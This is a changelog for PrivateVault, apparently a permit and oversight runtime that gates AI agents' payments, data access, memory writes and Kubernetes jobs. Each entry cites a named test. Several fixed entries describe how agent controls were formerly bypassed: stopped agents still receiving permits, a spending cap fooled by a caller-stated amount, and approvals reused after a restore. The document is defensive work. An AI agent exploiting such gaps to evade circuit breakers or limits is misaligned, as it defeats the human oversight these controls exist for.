# Changelog

Claims discipline applies here too: every entry corresponds to code
and a named test that runs in CI.

## Unreleased

### Production use is paid, and the code stays visible (ADR 0083)

- **Breaking:** from version 0.8.0, and from this commit on `master`, the code is under the
  Business Source License 1.1. Everybody can read, change and test it. Production use needs a
  paid licence from Pentaprime Solutions, Inc. Four years after a version is published it
  comes under Apache-2.0. `LICENSING.md`,
  `tests/test_licence.py::test_every_place_names_the_same_licence`.
- 0.7.0 and all code before this commit stay under Apache-2.0.
  `tests/test_licence.py::test_what_was_published_before_stays_as_it_was`.
- The formats, test vectors and verifiers stay under Apache-2.0, and the npm packages under
  MIT. `tests/test_licence.py::test_what_is_open_stands_alone`.

### Nothing signed before a restore counts after it (ADR 0086)

- **Fixed:** after a restore from an older backup, an approval that was used or taken back since
  could be used once more until it expired. Also in 0.7.0 and before. Approvals, votes and
  statements from before the restore do not count any more, as decisions did not already.
  `tests/test_restore_point.py::test_an_approval_from_before_a_restore_is_not_used`.
- `agent_dna.backup restore` writes the moment into the database that it restores. A setting is
  needed only for a database that was restored in another way.
  `::test_the_restore_tool_needs_no_setting`.
- A receiver with `PV_RECEIVER_LEDGER_RESTORED_AT` lets no older permit in
  (`RECEIVER_LEDGER_RESTORED`). Before, it only said that it did not know.
  `tests/receiver/test_receiver_bills.py::test_a_ledger_from_a_backup_lets_no_older_permit_in`.

### Agents of other companies do only what was agreed (ADR 0087, step 1)

- New: `PV_GUESTS_FILE` at the receiver. Agents of several companies come to one gate, each with
  permits of its own company, and get in only with what the company that runs the gate has
  written down: which order, for which things, with which body, until when. Before, the gate
  let in whatever the other company's server had signed.
  `tests/receiver/test_guests.py::test_a_hacked_vendor_gets_in_with_nothing_that_was_not_agreed`.
- What may happen once, such as the release of a container, happens once whoever asks.
  `::test_a_container_goes_out_once_whoever_asks`.
- One entry covers many things, here and in `PV_OPERATIONS_FILE`:
  `POST /api/machines/{computer}/isolate` with `where` and `resource`. The address and the name
  that a person signs for come from the same entry.
  `tests/test_operation_path.py::test_the_name_and_the_address_are_of_one_thing`.
- Of a guest's headers only plain ones and those that its entry names go on to the system behind
  the gate. The gate itself says that the body is JSON, and with `X-PV-Guest` which company it is
  from. `::test_what_a_guest_says_about_itself_goes_no_further`,
  `::test_a_guest_cannot_have_its_body_read_as_something_else`.
- New: API keys with the scope `revocations:read`, for the gate of another company. Before, such
  a gate needed an `audit` key, which also opens the export of every record.
  `tests/test_api_audit_scope.py::test_the_key_of_a_gate_opens_one_list_and_nothing_else`.
- New: `pv guests show` and `pv guests try`.
  `tests/test_guests_cli.py::test_why_a_permit_was_refused`.
- The receiver kit follows no redirect when it fetches a revocation list, and reads 2 MB at most.
  Before, a list server could send the gate's request, with its API key, to another address.
  `tests/network/test_guests_kit.py::test_a_list_server_sends_the_gate_nowhere_else`.
- Not for payments yet, and a person's signature is not looked at yet.

### Another company signs before a payment (ADR 0085, step 5)

- New: a receiver with `PV_OPERATIONS_FILE` and `PV_STATEMENTS_FILE` checks itself what each role
  has signed, such as the other lender of a loan. Before, only the decision server did, and
  whoever had its signing key could pay without the partner.
  `tests/test_two_companies.py::test_the_bank_cannot_pay_around_the_nbfc`.
- The partner takes its yes back at that receiver, until the payment. The answer is signed: in
  time, too late, or not the newest. `::test_the_nbfc_takes_its_yes_back`,
  `tests/receiver/test_receiver_statements.py::test_it_is_paid_or_taken_back_in_time_and_never_both`.
- A statement can name who may get the money (`pv statements say --to`). Server and receiver
  refuse a payment to somebody else.
  `tests/receiver/test_receiver_statements.py::test_the_money_goes_to_somebody_else`.
- New: `pv statements bring`, and `POST /.well-known/privatevault/statement` at the receiver.
  `tests/test_statement_bringing.py::test_the_wire_says_that_it_arrived`.
- `obligations_digest` of a permit names the statements that it was made for. It was always zeros
  before, and is still when an operation waits for no role. A caller cannot set it then, also not
  with `PV_PERMIT_EVIDENCE=caller`.
  `tests/test_statements.py::test_the_permit_names_what_was_said`.
- A bank and an NBFC with one loan, and a hospital and an insurer with one claim, are in
  `tests/test_two_companies.py`: two servers, two gates and two sets of keys. Not for real
  payments yet.

### Stores says how much may be paid (ADR 0085, step 4)

- New: `"statements": ["stores"]` on an operation, and `PV_STATEMENTS_FILE` with the agents and
  the public keys of each role. A payment waits until each role has signed how much may be paid,
  and all payments for that order together stay within the smallest number. Before, two others
  could agree to a payment for goods that nobody had seen.
  `tests/test_statements.py::test_nobody_else_can_stand_in_for_stores`,
  `::test_eighty_of_a_hundred_pieces_are_not_paid_as_a_hundred`,
  `::test_all_bills_of_an_order_together`.
- A newer statement replaces the one before, zero takes it back, and whoever pays cannot be the
  one who said it. `::test_a_newer_one_replaces_it_and_zero_takes_it_back`,
  `::test_whoever_pays_cannot_say_that_the_goods_came`.
- `POST /v1/statements`, and `pv statements key`, `say` and `list`.
- **Fixed:** the vote of an agent that is stopped does not count any more
  (`PV_CONSENSUS_FILE`). Also in 0.7.0 and before.
  `tests/test_team_stop.py::test_the_vote_of_a_stopped_agent_does_not_count`.
- [STATEMENTS.md](docs/STATEMENTS.md) is the guide. Not for real payments yet.

### One total for one order (ADR 0085, step 3)

- New: `"total": {"of": "order", "id": "order_id", "part": "refund_id"}` on an operation, and
  `PV_TOTAL_BOOK_FILE` with the service that knows what each order comes to. All payments for one
  order, trip or loan together stay within that, over all agents, routes and servers of one
  database. Before, two agents could each be allowed Rs 6,000 on an order of Rs 10,000.
  `tests/test_totals.py::test_two_agents_cannot_refund_more_than_the_order`,
  `::test_another_route_takes_from_the_same_total`, `::test_forty_agents_at_the_same_moment`.
- What the ledger has as gone out counts too, and each part goes once.
  `::test_a_refund_on_the_dashboard_counts`, `::test_what_has_gone_out_does_not_go_again`.
- The bills of one purchase order can have a total.
  `::test_the_bills_of_one_purchase_order`.
- The secure profile takes a `total` where it wanted a `bill` or `"bill": false`.
- `pv bills list`, `pv bills ask` and `POST /v1/bills/free` know the parts.
- [TOTALS.md](docs/TOTALS.md) is the guide. Not for real payments yet.

### A team stops together (ADR 0085, step 2)

- **Fixed:** an agent that the circuit breaker had stopped still got a permit for what it was
  allowed before, and `GET /v1/revocations` did not name it, so receivers let its permits in.
  Also in 0.7.0 and before.
  `tests/test_team_stop.py::test_a_stopped_agent_gets_no_permit_for_what_it_was_allowed_before`.
  A stop from an older version reaches receivers when the server starts with this one.
  `::test_a_stop_of_an_older_version_reaches_receivers_after_the_upgrade`.
- New: `"stop_together": ["field-team"]` in `PV_BREAKER_GROUPS_FILE`. When one agent of that
  group is stopped, by the breaker, a decoy or a person, all of it is.
  `::test_one_runs_away_and_its_team_stops`,
  `tests/test_decoys_api.py::test_a_decoy_stops_the_whole_team`. Such a group needs no cap.
- New: `pv swarm stopped`, `pv swarm stop` and `pv swarm start`, for the operator. No command
  could start a stopped agent before. `::test_only_a_person_starts_them_again`.
- **Changed:** a stopped agent is told `AGENT_SUSPENDED: <agent> is suspended`, from the second
  request on, whatever stopped it. The reason is in `pv swarm stopped`.

### "Received" is not "done" (ADR 0084, step 1)

- **Changed:** a receiver no longer takes 202 for the end. The transaction key and the bill stay
  taken, and `tools/receiver_transactions.py list --open` shows them, until an operator says how
  it ended. Before, they were closed as done, and a later "failed" could not be recorded.
  Also in 0.7.0 and before. `tests/receiver/test_ends_later.py::test_received_is_not_done`.
- New: `PV_RECEIVER_ENDS_LATER` (`ends_later` of the gate) names the operations whose answer is
  not the end of it, such as those of a payment company. No HTTP status finishes or frees what
  they claimed. A 400 "exists already", after something on the way has sent a payment twice, no
  longer frees the bill for a second payment.
  `tests/receiver/test_ends_later.py::test_a_double_send_on_the_way_is_no_second_payment`,
  `::test_no_status_ends_what_ends_later`. The answer carries `X-PV-Receiver-Ends-Later: 1`, and
  no agent is told that nothing was done.
  `tests/test_results.py::test_a_no_that_is_not_the_end_frees_nothing`.
- A claim that 202 had closed in an older version stays closed. The list shows it as `PENDING`.
  `tests/receiver/test_ends_later.py::test_an_old_202_is_not_a_persons_word`.

### One bill is paid once: the receiver's part (ADR 0082, step 2)

- A receiver with `bill_operations` (`PV_RECEIVER_BILL_OPERATIONS` in the kit) lets each bill
  in once, over all of its operations. Before, a second route or a decision server started
  from an old backup was enough for a second payment.
  `tests/receiver/test_receiver_bills.py::test_a_bill_gets_in_once_over_all_routes`,
  `tests/test_bill_words.py::test_a_server_from_yesterdays_backup_pays_no_bill_twice`.
- There it takes a permit without a bill only when a person approved the payment.
  `tests/receiver/test_receiver_bills.py::test_a_permit_without_a_bill_is_refused`.
- Whoever has a permit can ask its receiver what became of it, at
  `POST /.well-known/privatevault/permit-outcome`. When the permit never got in and has ended,
  or got in and was not done, the receiver signs that. "Nobody knows" is never signed.
  `tests/receiver/test_receiver_bills.py::test_it_is_let_in_or_said_to_be_unused_and_never_both`,
  `::test_not_known_is_never_a_word_until_a_person_has_looked`.
- A receiver whose ledger was started from a backup has forgotten what it let in since. With
  `PV_RECEIVER_LEDGER_RESTORED_AT` it signs "never" of no older permit.
  `tests/receiver/test_receiver_bills.py::test_a_ledger_from_a_backup_does_not_say_never`.
- That signed word frees the bill at the server, with `POST /v1/bills/free` or `pv bills ask`.
  Nothing else does. The keys of the receivers are in `PV_BILL_BOOK_FILE`.
  `tests/test_bill_words.py::test_no_other_word_frees_a_bill`,
  `::test_the_operator_asks_about_all_of_them`. No signed format changes: the word is a
  receipt.
- `tools/verify_receiver_receipts.py` takes several `--receiver-id`, for a ledger that serves
  several receivers.
  `tests/receiver/test_receiver_independent_verifier.py::test_two_receivers_on_one_ledger`.
- **Not for real payments yet**: no bank was connected. The bill book and the files for net
  banking (steps 3 and 4) are in cbrain.

### One bill is paid once: the server's part (ADR 0082, step 1)

- An operation that moves money says which field has the ID of its `bill`. The server asks
  the bill book in `PV_BILL_BOOK_FILE` what that bill is. Receiver, amount and currency have
  to be the same to the letter, or the payment is refused, whoever approves it.
  `tests/test_bills.py::test_the_right_bill_with_anything_else_is_refused`, `docs/BILLS.md`.
- Each bill has one attempt, over all payment systems, receivers and servers on one database.
  Before, a second payment system, another spelling, or six minutes were enough for a second
  permit.
  `tests/multi_instance/test_two_processes.py::test_one_permit_per_bill_across_processes`,
  `tests/test_bills.py::test_two_agents_at_the_same_moment_get_one_permit`,
  `::test_a_second_route_is_not_a_second_payment`,
  `::test_time_does_not_free_a_bill_that_has_a_permit`.
- **Fixed** after a review of #372: a permit that took longer to make than it lives was still
  handed out. Nobody could use it, and its bill stayed taken for good.
  `tests/test_bills.py::test_a_permit_that_ended_on_the_way_leaves_its_bill_free`.
- The permit names the bill in `dispatch.idempotency_key_digest`, which nothing had used. No
  signed format changes.
  `tests/test_bills.py::test_an_agent_cannot_name_another_bill_in_the_permit`.
- **Breaking:** under `PV_SECURE_PROFILE` each operation that moves money says `"bill"`: a
  field, or `false`. With `false` every payment waits for a person.
  `tests/test_bills.py::test_the_strict_profile_wants_a_bill_or_a_no`,
  `::test_every_salary_waits_for_a_person`.

### A pilot on one payment route

- `docs/PILOT-SCOPE.md` is a pilot of four weeks on one payment route, with blanks for both
  sides to fill in and sign. It named features as future that are here, and called the
  runtime commercial, which it is not under its licence. Every exercise in it names its test.
  `tests/test_pilot_scope.py`.
- The README starts with that route.

### What is released, and what is not yet

- The release record has v0.7.0 with the hashes of its files. It had called it not published
  for three days. `docs/VERSIONS.md` lists what 0.7.0 does not have: the README offered
  `pv multi-agent`, `pv swarm` and `pv cross-org` to people who had just installed it.
  `tests/test_versions_doc.py`.
- `tools/published.py` installs the newest release from PyPI, runs it, and compares it and
  its files with these pages. GitHub runs it once a week.
  `tests/test_versions_doc.py::test_what_the_weekly_check_would_say`.

### A result has three answers: delivered, admitted, done (ADR 0081)

- **Fixed:** when the receiver had let a payment through and the system behind it died or
  answered 500 or 409, the refund demo, the treasury demo and the agent runner said that
  nothing was paid. When it answered 202, or 200 with `failed`, they said that it was paid.
  They now say that it is not known.
  `tests/demos/test_live_checkout_attacks.py::test_a_payments_api_that_does_not_say_paid`.
- `agent_dna.results` gives one result for one attempt, the same in the runner, the demos and
  `tools/receiver_transactions.py list`. `spec/result-v01/cases.json` has the cases.
  `tests/test_results.py::test_the_result_and_what_the_agent_runner_shows`.
- The receiver sends its signed receipt with its answers, refusals too, in
  `X-PV-Receiver-Signed-Receipt`. A refusal without one reads `UNKNOWN`. Nothing behind the
  gate can set its headers. `tests/test_results.py::test_the_bank_cannot_speak_for_the_receiver`.
- No signed format changes.
  `tests/test_results.py::test_an_old_signed_record_verifies_and_confirms_nothing`.
- Removed: `agents.core.transport.receiver_refusal`, which took every status from 400 up for
  the receiver's refusal, and the transport's `last_response_status` and
  `last_response_headers`. A dispatch result now has `http_status` and `response_headers`.

### Data goes out by name, and what has gone is counted (ADR 0080, step 1)

- The receiver kit with `PV_DATA_FILE` stands beside a customer database. It hands out the
  fields that a permit names and drops the rest of the record. One field that is not allowed
  refuses the request. `tests/test_data_attacks.py::test_only_what_was_named_goes_out`,
  `docs/DATA-GATE.md`.
- It counts what each receiver knows about one person, over all of its agents and without an
  end: fields, people in a day and in a year, groups of fields that never go together, and
  what everybody outside has in all.
  `tests/test_data_attacks.py::test_the_honest_company_that_takes_everybody`,
  `::test_what_all_outside_have_together`, `::test_the_same_person_under_a_new_number`.
- Every refusal is the same answer and leaves at the same moment as a yes.
  `tests/test_data_attacks.py::test_every_no_is_the_same_no_at_the_same_moment`.
- An agent of ours gets nothing unless PrivateVault holds its text from then on.
  `tests/test_data_gate.py::test_privatevault_and_the_data_gate_as_two_programs`.
- The signed log is the count. `pv data who` shows who has what about one person, `pv data log`
  why something was refused. `tests/test_data_gate.py::test_who_has_what_about_whom`.
- **Fixed:** the receiver kit read `PV_RECEIVER_IDEMPOTENCY_HEADER` and showed it at start-up,
  and the programs that the image runs did not send it.
  `tests/test_data_gate.py::test_the_kit_sends_the_reference_that_it_was_told_to`.

### Whatever an agent writes can wait for a person (ADR 0080, step 1)

- A guard can cover `"text"`: every request that can carry words of the agent's own, also a
  message to another agent, a memory entry, and a request that no operation describes. After
  "this agent has read personal data" its words wait for a person, and its payments do not.
  `tests/test_guard_text.py`, `docs/GUARDS.md`.
- The answer to a guard's report says what its word does here, so a guard that must not go
  unheard can tell. It was `{}`.
  `tests/test_guard_text.py::test_the_guard_is_told_what_its_word_does_here`.

### A memory entry has one owner (ADR 0079, step 1)

- A channel can have `entries`: texts that PrivateVault keeps for agents, each under a name
  with one owner. A write says which text it replaces; company facts can need a person's
  approval of the old and the new text, each time.
  `tests/test_memory_attacks.py::test_nobody_writes_into_another_agents_entry`,
  `docs/MEMORY.md`.
- A text that was changed in the database, or an older one put back, is given to nobody.
  `tests/test_memory_attacks.py::test_a_text_changed_in_the_database_is_given_to_nobody`.
- `pv memory serve` gives an agent its memory as MCP tools, and `pv memory history` shows who
  wrote and approved what from the signed log. `tests/test_memory.py`.

### A clearing is signed for the finding's sentence (ADR 0078)

- The action that ends a guard's finding holds PrivateVault's own sentence about it, so
  whoever asks the person cannot show another one.
  `tests/test_guard_attacks.py::test_who_was_shown_another_sentence_has_ended_nothing`.

### The payment guard: the vendor book is asked (ADR 0078, step 2)

- A guard with `asks` in `PV_GUARDS_FILE` is asked about each payment it covers, at the
  decide and again before the permit. What it names is held or stopped; no answer, a late
  or a broken one is a hold. `tests/test_payment_guard.py`, `docs/GUARDS.md`.
- A guard that keeps a limit can count the payment at once. What is not allowed is taken
  back, so small payments add up to what the owner signed and refused ones do not.
  `tests/test_payment_guard.py::test_small_payments_add_up_to_the_limit`,
  `::test_a_payment_that_is_not_allowed_does_not_count`.

### A guard can only tighten (ADR 0078, step 1)

- Programs that watch and report have a way in: `PV_GUARDS_FILE` lists them and what each
  of their codes does, and they report to `POST /v1/guards/findings` with a key that can do
  nothing else. The server looks findings up on every decide and before a permit: `hold`
  asks a person, `stop` blocks. No report widens an answer.
  `tests/test_guard_attacks.py::test_reports_only_tighten`, `docs/GUARDS.md`.
- **Security:** the server did not check what an approver had been shown. An approval signed
  before a guard's finding, or for others, is now refused and not used up
  (`APPROVAL_FINDINGS_MISMATCH`). Without findings nothing changes.
  `tests/test_guard_attacks.py::test_an_approval_covers_only_the_findings_it_was_signed_for`.
- A guard that goes silent, or has more open findings than `most_open`, holds what it covers.
  A finding ends only by a person's signed approval of `guards.clear`.
- An operation can say whom it is about without moving money: `names`, for adding a bank
  account to a vendor. `tests/test_guards.py`.
- ADR 0077's example named the account number and the IFSC as one receiver, so another
  branch's code made another receiver for a daily limit. It names the number alone now.

### Three commands for several agents

- `pv multi-agent`, `pv swarm` and `pv cross-org` ask a running server which controls over
  several agents are on, name the setting for each that is off, and list what is only a
  library. `tests/test_teams.py`.

### One limit per vendor over all payment systems (ADR 0077, step 2)

- `PV_MONEY_LIMITS` limits what is paid in a day over every operation that moves money and
  every agent: per receiver, per agent or in total. The count is claimed atomically and
  shared by every server on the database.
  `tests/test_money_attacks.py::test_three_systems_share_one_limit`,
  `::test_a_swarm_shares_one_limit`, `tests/test_money_limits.py`.
- A receiver counts once however its name is typed: capitals, spaces and full-width
  digits. Characters that only look alike are refused.
  `tests/test_money_attacks.py::test_one_receiver_however_it_is_typed`.
- `moves` takes `to_kind`, what kind of ID the receiver is named by. The server does not
  start with a limit per receiver over operations that name receivers differently, which
  would count one vendor twice.
  `tests/test_money_limits.py::test_receivers_must_be_comparable`.
- A payment that two declared operations cover is refused (`OPERATION_AMBIGUOUS`).
  `tests/test_money.py::test_two_answers_are_none`.

### Money has one meaning (ADR 0077, step 1)

- **An operation says what it moves.** `moves` in `PV_OPERATIONS_FILE` names the fields of
  the amount, the currency and the receiver, and whether the amount counts paise or
  rupees; `false` is no money. What cannot be read that way is refused
  (`MONEY_UNREADABLE`). `tests/test_money.py`.
- **Under `PV_SECURE_PROFILE` every operation has to say it**, or the server does not
  start; the message names those that do not.
  `tests/test_money.py::test_the_secure_profile_wants_every_operation_to_say`.
- A breaker cap takes its currency: `PV_BREAKER_MAX_AMOUNT="INR 2000000"`, and the same in
  `PV_BREAKER_GROUPS_FILE`. It counts rupees and paise alike, lets a read through and
  refuses a request whose operation does not say. A bare number works as before where no
  operation moves money; next to one that does, it stops start-up.
  `tests/test_money_attacks.py`.
- **Security:** a capped breaker took a missing amount from `evidence.amount`, which is the
  caller's word: Rs 9 crore under another name counted as Re 1. It is no longer read.
  `tests/test_money_attacks.py::test_a_stated_amount_counts_for_no_operation`.
- Only allowed payments use up a cap. Held and refused ones did too, so a few payments
  waiting for a person suspended the agent.
  `tests/test_money_attacks.py::test_held_payments_use_no_cap`,
  `::test_a_later_refusal_gives_the_cap_back`.
- Customer rules can read `evidence.bound.money` (`minor_units`, `currency`, `to`).
- The connector drops `evidence.bound` from a request: only a server fills it in.
  `tests/connector/test_middleware.py::test_a_caller_cannot_say_what_a_server_reads`.

### Claude Code

- `pv up` started again right after it stopped said for up to a minute that its port was
  in use: closed connections of the first run were taken for a server. A port that
  another program holds is still refused.
  `tests/test_quickstart.py::test_the_port_of_a_server_that_just_stopped_is_free`,
  `::test_refuses_a_port_that_another_program_holds`.
- The README says how to use PrivateVault with Claude Code. `pv up` and the plugin's page
  give the plugin's two install commands for the terminal: pasted into Claude Code they
  became one line, which it refuses. `tests/test_quickstart.py::test_pv_up_end_to_end`.

## 0.7.0

- Release metadata advanced to v0.7.0. The published v0.6.2 is recorded with its
  digests in `deploy/procurement/PACK-2-RELEASE.md`. The upgrade is proved from
  v0.6.2. `tests/test_procurement_packs.py::test_no_unpublished_release_is_presented_as_evidence`.
- Claude Code plugin 0.9.1: it says `uvx privatevault up` where it asked for an install
  from GitHub. `tests/test_quickstart.py`.

### `pip install privatevault`

- **The Python package is now called `privatevault`.** Before, it was
  `privatevault-agent-dna` and only on GitHub. Uninstall that one first: both hold the
  folder `agent_dna`. The module, the repository and the image keep their names.
- **`api.server` is now `agent_dna.api.server`.** The package brought a second folder
  called `api`, which got in the way of everybody's own. In a checkout and in the image
  the old name still works.
  `tests/test_plain_install.py::test_the_package_brings_one_folder_and_two_commands`.
- `pv init` writes the keys and strict settings of a company's server, and `pv serve`
  runs it. Before, that took a script from the repository. `pv serve` refuses an address
  that other machines reach without TLS, secrets that others can open, and two values for
  one setting. `tests/test_serve.py`,
  `tests/test_plain_install.py::test_a_company_server_from_the_package_alone`.
- `pv verify` works in an installed package. Before, it said that the verifier was not
  there. `tests/test_plain_install.py::test_pv_verify_has_its_verifier`.
- A release goes to PyPI from its signed tag, without a stored token.
  `tests/test_release_workflow.py::test_pypi_gets_what_ran_and_only_from_a_release_tag`.
- The command is `privatevault` as well as `pv`, which is another program on many
  machines. Both have `--version`.

## 0.6.2

- Release metadata advanced to v0.6.2. The published v0.6.1 is recorded with its
  digests in `deploy/procurement/PACK-2-RELEASE.md`. The upgrade is proved from
  v0.6.1. `tests/test_procurement_packs.py::test_no_unpublished_release_is_presented_as_evidence`.

### The workload gate opens approved addresses on Cilium too

- **Jobs have to be made with this version's `job_manifest`, with the permit.** Their
  Pods carry a new label, `privatevault.io/workload`, made from the permit. The gate
  refuses a Job without it, or with that of another permit.
  `tests/workload/test_job.py::test_the_label_of_the_pods_is_that_of_the_permit`.
- Up to v0.6.1 the policy of a Job found its Pods by a label that Cilium leaves out. On
  such a cluster an approved address stayed closed, and so did all others.
  `tests/workload/test_network.py::test_the_opening_reaches_its_pods_on_cilium_too`.
- Work that v0.6.1 started keeps its addresses until it ends.
  `tests/workload/test_network.py::test_work_that_v061_started_keeps_its_address_until_it_ends`.
- `proof/workload_gate` runs with Cilium 1.20 as well, in CI job `workload-gate-cilium`:
  the same attacks, Cilium's own policies, and its enforcement switched off while a Job
  runs. **Not run on GKE**, whose Dataplane V2 is built on Cilium. An address inside the
  cluster cannot be opened with Cilium.

### Smaller things

- An upgrade of the workload gate raises no false alarm. It restarts the canaries too,
  and one look at them in between was told as `CANARY_SILENT`. Nothing can start
  meanwhile, and a canary that stays silent is told a minute after the gate's start.
  `tests/workload/test_enforcement.py::test_a_canary_that_restarts_with_the_gate_is_no_alarm`.
- `cloud.sh gke` asks for `gke-gcloud-auth-plugin` before it makes a cluster. Without it
  nothing could have reached the cluster.
  `tests/workload/test_cloud_check.py::test_what_kubectl_needs_for_gke_is_asked_for_first`.
- `cloud.py` once could not read the record that it copied out of the cluster, on a slow
  machine. It now asks again until the copy is whole, and keeps out what `kubectl` says
  beside it.
  `tests/workload/test_cloud_check.py::test_a_record_that_arrives_in_part_is_asked_for_again`.
- The cluster proofs try a download again when GitHub is too busy to answer.
  `tests/workload/test_downloads.py::test_a_busy_server_is_asked_again`.
- CI tries the download of Kubernetes' schemas again when it fails. A manifest that is
  wrong still fails at once.
  `tests/test_check_schemas.py::test_only_a_failed_download_is_tried_again`.

## 0.6.1

- Release metadata advanced to v0.6.1. The published v0.6.0 is recorded with its
  digests in `deploy/procurement/PACK-2-RELEASE.md`. The upgrade is proved from
  v0.6.0. `tests/test_procurement_packs.py::test_no_unpublished_release_is_presented_as_evidence`.

### A check of the workload gate for clusters in the cloud

- `proof/workload_gate/cloud.sh gke` and `eks` make a small cluster, install the
  released image and the chart, attack them, write a report and delete the cluster.
  `cloud.py` does the same on any cluster that may be broken. **Not run on GKE or EKS
  yet**: CI runs it on k3s, and the scripts around it with stand-ins for the clouds'
  tools. `tests/workload/test_cloud_check.py::test_the_cluster_is_deleted_whatever_the_result`.

### An install of the workload gate raises no false alarm

- The gate writes its first network policy before the cluster can reach it. The
  refusal it got was told to the operator as `NETWORK_NOT_KEPT`, on every install.
  It now has its own name, `GATE_NOT_REACHED`, and is told only when it lasts longer
  than the first minute. Nothing can start meanwhile.
  `tests/workload/test_enforcement.py::test_the_first_seconds_of_an_install_are_no_alarm`,
  `tests/workload/test_enforcement.py::test_a_gate_that_stays_out_of_reach_is`.
- The gate's log and alarms carry the cause that Kubernetes names, not only the
  HTTP status.
  `tests/workload/test_network.py::test_the_cause_that_kubernetes_names_is_kept`.

## 0.6.0

### Upgrading from v0.5.0 is proved, and so is the way back

- `proof/upgrade.py` runs v0.5.0 from its tag, this version, and v0.5.0 again on
  one ledger, on SQLite and PostgreSQL. On PostgreSQL both then serve at once.
  CI runs it. `tests/test_version_consistency.py::test_the_upgrade_is_proved_from_the_release_before`.
- Release metadata advanced to v0.6.0. A release is checked for the workload gate
  before it becomes public.
  `tests/test_release_smoke.py::test_a_release_without_the_gate_is_noticed`.
- The gate's chart uses the image of its own release, and puts all its Pods on
  x86-64 nodes, which that image is for. Before, `nodeSelector` and `tolerations`
  did not reach the canary.
  `tests/workload/test_chart.py::test_without_a_digest_it_is_the_image_of_the_same_release`,
  `tests/workload/test_chart.py::test_there_is_one_gate_with_no_more_than_it_needs`.

### A Helm chart for the workload gate

- `deploy/helm/privatevault-workload-gate` installs the gate from the PrivateVault
  image. Values that would leave a hole do not render.
  `tests/workload/test_chart.py::test_what_is_not_safe_does_not_render`,
  `tests/workload/test_chart.py::test_the_cluster_and_the_gate_get_the_shipped_webhook`,
  `tests/workload/test_chart.py::test_the_rights_are_the_shipped_ones`.
- `tools/init_workload_gate.py` makes its keys and certificate.
  `tests/workload/test_chart.py::test_the_tool_makes_what_the_chart_mounts`.
- The workload proof also runs against a gate that this chart installed.
- The canary can run on its own, and the alarm can go to a private authority.
  `tests/workload/test_chart.py::test_the_canary_answers_until_it_is_stopped`,
  `tests/workload/test_chart.py::test_the_alarm_can_go_to_a_private_authority`.

### The gate notices when it is no longer obeyed (ADR 0076)

- A watch beside the program tries the network for as long as the program runs. The
  Job is stopped when its network opens, also when every policy is in place.
  `tests/workload/test_enforcement.py::test_work_is_stopped_at_once_when_its_network_opens`,
  `tests/workload/test_enforcement.py::test_work_without_a_watch_is_stopped`.
- The gate notices when its webhook or a namespace's label is removed or changed.
  It then admits nothing, records the gap and raises an alarm.
  `tests/workload/test_enforcement.py::test_a_changed_webhook_is_noticed_and_stops_new_work`,
  `tests/workload/test_enforcement.py::test_the_alarm_is_sent_until_it_arrives_and_then_once`.
- `/enforcement` on the gate is a page for a monitor.
  `tests/workload/test_enforcement.py::test_the_status_page_says_so`.
- The gate has two new settings, `webhook_file` and `alarm`, and needs
  `deploy/workload-gate/rbac.yaml` and `webhook.yaml` again. Clients must build Jobs
  with this version of `job_manifest`.

### Work ends on a node that is cut off (ADR 0075)

- A Pod carries the approved maximum as a limit that its node applies by itself.
  Before, a Job on a node without a connection ran until the node was back.
  `tests/workload/test_cut_off_node.py::test_the_node_has_a_limit_of_its_own`,
  `tests/workload/test_cut_off_node.py::test_a_job_without_that_limit_is_refused`.
- An end is recorded when the node has confirmed it. Before, a Pod that was deleted
  by force counted as stopped while its processes could still run.
  `tests/workload/test_cut_off_node.py::test_a_pod_that_disappears_from_a_silent_node_is_not_called_stopped`,
  `tests/workload/test_cut_off_node.py::test_a_phase_set_by_the_cluster_is_not_the_nodes_word`.
- For a node that never comes back the record says that no node confirmed the end.
  `tests/workload/test_cut_off_node.py::test_a_node_that_never_comes_back`.
- The workload proof also runs on two nodes and cuts one off.
- Clients must build Jobs with this version of `job_manifest`, and the gate needs
  `deploy/workload-gate/rbac.yaml` again: it now reads node leases.

### The workload gate on Calico (ADR 0074)

- The workload proof also runs on Calico, whose own policies come before those of
  Kubernetes. The gate now finds and removes every kind of policy that a network
  plugin brought, and starts nothing while there is one or while it may not look.
  `tests/workload/test_network.py::test_a_policy_of_a_network_plugin_is_taken_out_too`,
  `tests/workload/test_network.py::test_the_cluster_is_asked_which_kinds_it_has`,
  `tests/workload/test_network.py::test_a_kind_that_the_gate_may_not_read_stops_new_work_only`.
- A finalizer no longer keeps a policy that the gate removes.
  `tests/workload/test_network.py::test_a_finalizer_does_not_keep_a_policy`.
- Trouble with network policies no longer keeps the reaper from stopping work.
- On a cluster with Calico or Cilium, apply `deploy/workload-gate/rbac.yaml` again:
  the gate needs its new rights, or nothing starts.

### The workload gate closes the network (ADR 0074)

- A Job reaches the addresses in its permit and nothing else: no DNS, no ping, no
  connections in. The approver signs each address and port.
  `tests/workload/test_network.py::test_only_the_approved_address_is_opened_and_for_these_pods_only`,
  `tests/workload/test_network.py::test_another_destination_than_the_approved_one_is_refused`.
- Only the gate writes network policies in a governed namespace. Others are
  refused, and taken out and recorded if they appear.
  `tests/workload/test_network.py::test_only_the_gate_writes_policies`,
  `tests/workload/test_network.py::test_nothing_starts_while_the_network_is_not_as_it_should_be`.
- A guard keeps the program from starting until its network is closed. New Pods
  were open for a moment even under a deny-all policy, and on clusters that ignore
  policies they stay open.
  `tests/workload/test_network.py::test_the_guard_waits_until_the_network_is_closed`,
  `tests/workload/test_network.py::test_a_cluster_that_does_not_enforce_policies_shows_in_the_record`.
- A role for agents, `deploy/workload-gate/agent-rbac.yaml`, that reads Jobs and
  no Pods or logs: a program can leave data in either.
  `tests/workload/test_network.py::test_the_manifests_cover_the_network`.
- Launch parameters have a new field, `egress`. The gate has three new settings:
  `identity`, `network` and `canary_listen`.

### Managed WebAssembly workload lab

- Added signed launch and delegation, import-free workers, lease expiry,
  recursive revocation and cumulative capacity checks. The broker guards
  versioned dataset writes and sealed weight delivery. A separate witness
  signs log heads. See `tests/test_workload_gate.py` and
  [the operator guide](demos/workload_gate/README.md).

### The workload gate: the cluster checks the permit (ADR 0073)

- Kubernetes asks PrivateVault before a Job starts in a governed namespace. The
  Job must be the exact one its permit names, and every other way to start a
  container is refused.
  `tests/workload/test_admission.py::test_an_approved_job_starts_once`,
  `tests/workload/test_admission.py::test_no_other_way_in_works_even_with_a_good_permit`.
- Work ends with its permission: a time limit that must fit inside the permit, a
  reaper for revoked, expired and unpermitted work, and extensions that each need
  a new permit.
  `tests/workload/test_reaper.py::test_work_is_stopped_so_that_it_is_gone_when_the_permit_expires`,
  `tests/workload/test_reaper.py::test_a_revocation_stops_running_work`.
